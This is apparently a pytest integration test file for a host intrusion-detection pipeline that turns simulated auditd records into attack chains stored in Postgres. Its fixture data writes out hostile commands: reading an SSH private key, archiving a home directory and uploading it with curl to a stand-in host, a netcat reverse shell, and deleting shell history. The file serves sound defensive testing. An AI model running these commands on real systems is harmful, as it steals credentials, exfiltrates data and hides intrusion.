"""Attack chains end to end: audit records -> Redis -> chain worker -> Postgres
-> gateway read model.

Marked ``integration``: runs against the real Redis and migrated Postgres of
the integration job, and skips locally when they are absent. As in
test_node_pipeline, NODE_E2E_REQUIRE turns that skip into a failure.
"""

import os
import sys
import uuid

import pytest

_BACKEND = os.path.join(os.path.dirname(__file__), "..")
for _dir in ("ai-engine", "data-collector", "api-gateway", ""):
    sys.path.insert(0, os.path.join(_BACKEND, _dir))

pytestmark = pytest.mark.integration

REDIS_URL = os.environ.get("NODE_E2E_REDIS_URL", "redis://localhost:6379")
DATABASE_URL = os.environ.get(
    "NODE_E2E_DATABASE_URL", "postgresql://sentinel:sentinel@localhost:5432/sentinel"
)


def _unreachable(what: str) -> None:
    if os.environ.get("NODE_E2E_REQUIRE"):
        pytest.fail(f"{what} unreachable but NODE_E2E_REQUIRE is set")
    pytest.skip(f"{what} not reachable")


class Sensor:
    """Writes audit records the way auditd does, one process at a time."""

    def __init__(self, collector):
        self.collector, self.serial, self.clock = collector, 0, 1_760_000_000.0

    def run(self, pid, ppid, *argv, ses=7):
        self.serial += 1
        self.clock += 5
        stamp = f"msg=audit({self.clock:.3f}:{self.serial}):"
        name = argv[0].rsplit("/", 1)[-1]
        args = " ".join(f"a{i}={a.encode().hex()}" for i, a in enumerate(argv))
        self.collector.feed_lines(
            [
                f"type=SYSCALL {stamp} syscall=59 success=yes ppid={ppid} pid={pid} "
                f'uid=33 ses={ses} comm="{name}" exe="/usr/bin/{name}"',
                f"type=EXECVE {stamp} argc={len(argv)} {args}",
                f'type=CWD {stamp} cwd="/srv"',
            ]
        )


@pytest.fixture
def node(monkeypatch):
    redis = pytest.importorskip("redis")
    psycopg2 = pytest.importorskip("psycopg2")
    client = redis.from_url(REDIS_URL, decode_responses=True)
    try:
        client.ping()
    except Exception:
        _unreachable("Redis")
    try:
        conn = psycopg2.connect(DATABASE_URL)
    except Exception:
        _unreachable("PostgreSQL")
        return

    import auditd_source
    from node_collector import NodeCollector

    host = f"chain-test-{uuid.uuid4().hex[:8]}"
    stream = f"node:events:{host}"
    monkeypatch.setattr(auditd_source, "_HOSTNAME", host)
    monkeypatch.setenv("DATABASE_URL", DATABASE_URL)
    yield client, conn, stream, host, Sensor(NodeCollector(client, stream=stream))
    conn.rollback()
    with conn.cursor() as cur:
        cur.execute("DELETE FROM node_alerts WHERE hostname = %s", (host,))
        cur.execute("DELETE FROM node_chains WHERE hostname = %s", (host,))
    conn.commit()
    conn.close()
    client.delete(stream)


def _worker(client, stream):
    from chain_worker import ChainWorker
    from chains import ChainEngine

    return ChainWorker(client, ChainEngine(), stream=stream)


def _rows(conn, host):
    with conn.cursor() as cur:
        cur.execute(
            "SELECT chain_id::text, status, merged_into::text, origin, step_count "
            "FROM node_chains WHERE hostname = %s ORDER BY id",
            (host,),
        )
        return cur.fetchall()


def test_quiet_intrusion_reaches_the_console_without_any_alert(node):
    client, conn, stream, host, sensor = node
    sensor.run(100, 50, "bash")
    sensor.run(101, 100, "whoami")
    sensor.run(102, 100, "cat", "/home/dev/.ssh/id_rsa")
    sensor.run(103, 100, "tar", "czf", "/var/tmp/b.tgz", "/home/dev")
    sensor.run(104, 100, "curl", "-T", "/var/tmp/b.tgz", "https://x.example/ü\x00")
    sensor.run(105, 100, "rm", "/home/dev/.bash_history")

    worker = _worker(client, stream)
    assert worker.catch_up() == 6
    assert worker.persist(conn) == 1

    import chain_store

    listed = next(c for c in chain_store.list_chains(200) if c["hostname"] == host)
    assert listed["origin"] == "emergent" and listed["first_alert_at"] is None
    detail = chain_store.get_chain(listed["chain_id"])
    assert detail["alerts"] == []
    assert detail["graph"]["best_cut"]


def test_detail_carries_the_alerts_raised_along_the_chain(node):
    from node_consumer import NodeConsumer
    from node_scoring import RuleScorer

    client, conn, stream, host, sensor = node
    sensor.run(100, 50, "bash")
    sensor.run(101, 100, "nc", "-e", "/bin/sh", "10.0.0.9")
    detector = NodeConsumer(client, RuleScorer(), stream=stream, group=f"t-{host}")
    detector.ensure_group()
    assert detector.process_once(conn, block_ms=100) == 1
    worker = _worker(client, stream)
    worker.catch_up()
    worker.persist(conn)

    import chain_store

    (alert,) = chain_store.get_chain(_rows(conn, host)[0][0])["alerts"]
    assert "nc" in alert["summary"]


def test_chains_merge_when_a_link_between_them_appears(node):
    client, conn, stream, host, sensor = node
    worker = _worker(client, stream)
    sensor.run(100, 50, "curl", "-o", "/opt/up", "https://x.example/up")
    sensor.run(101, 100, "nc", "-l", "1")
    sensor.run(900, 800, "bash", ses=12)
    sensor.run(901, 900, "nc", "-l", "2", ses=12)
    worker.catch_up()
    worker.persist(conn)
    assert [r[1] for r in _rows(conn, host)] == ["open", "open"]

    sensor.run(902, 900, "/opt/up", ses=12)
    worker.catch_up()
    worker.persist(conn)
    first, second = _rows(conn, host)
    assert (first[1], second[1]) == ("open", "merged")
    assert second[2] == first[0]


def test_replaying_a_trimmed_stream_never_shrinks_a_chain(node):
    client, conn, stream, host, sensor = node
    sensor.run(100, 50, "bash")
    for i in range(4):
        sensor.run(101 + i, 100, "nc", "-l", str(i))
    worker = _worker(client, stream)
    worker.catch_up()
    worker.persist(conn)
    before = _rows(conn, host)

    client.xtrim(stream, maxlen=2, approximate=False)
    restarted = _worker(client, stream)
    restarted.catch_up()
    restarted.persist(conn)
    assert _rows(conn, host) == before


def test_new_activity_reopens_a_merged_chain(node):
    """Otherwise it would be written to a row that no list shows."""
    client, conn, stream, host, sensor = node
    worker = _worker(client, stream)
    sensor.run(900, 800, "nc", "-l", "2", ses=12)
    worker.catch_up()
    worker.persist(conn)
    with conn.cursor() as cur:
        cur.execute(
            "UPDATE node_chains SET status = 'merged', merged_into = chain_id "
            "WHERE hostname = %s",
            (host,),
        )
    sensor.run(901, 900, "nc", "-l", "3", ses=12)
    worker.catch_up()
    worker.persist(conn)
    ((_, status, merged_into, _, steps),) = _rows(conn, host)
    assert (status, merged_into, steps) == ("open", None, 2)


def test_app_role_can_read_but_not_alter_chains(node):
    _, conn, _, host, _ = node
    with conn.cursor() as cur:
        cur.execute("SELECT 1 FROM pg_roles WHERE rolname = 'sentinel_app'")
        if cur.fetchone() is None:
            pytest.skip("sentinel_app role not provisioned")
        for privilege, allowed in {
            "SELECT": True,
            "INSERT": False,
            "UPDATE": False,
            "DELETE": False,
        }.items():
            cur.execute(
                "SELECT has_table_privilege('sentinel_app', 'node_chains', %s)",
                (privilege,),
            )
            assert cur.fetchone()[0] is allowed, privilege
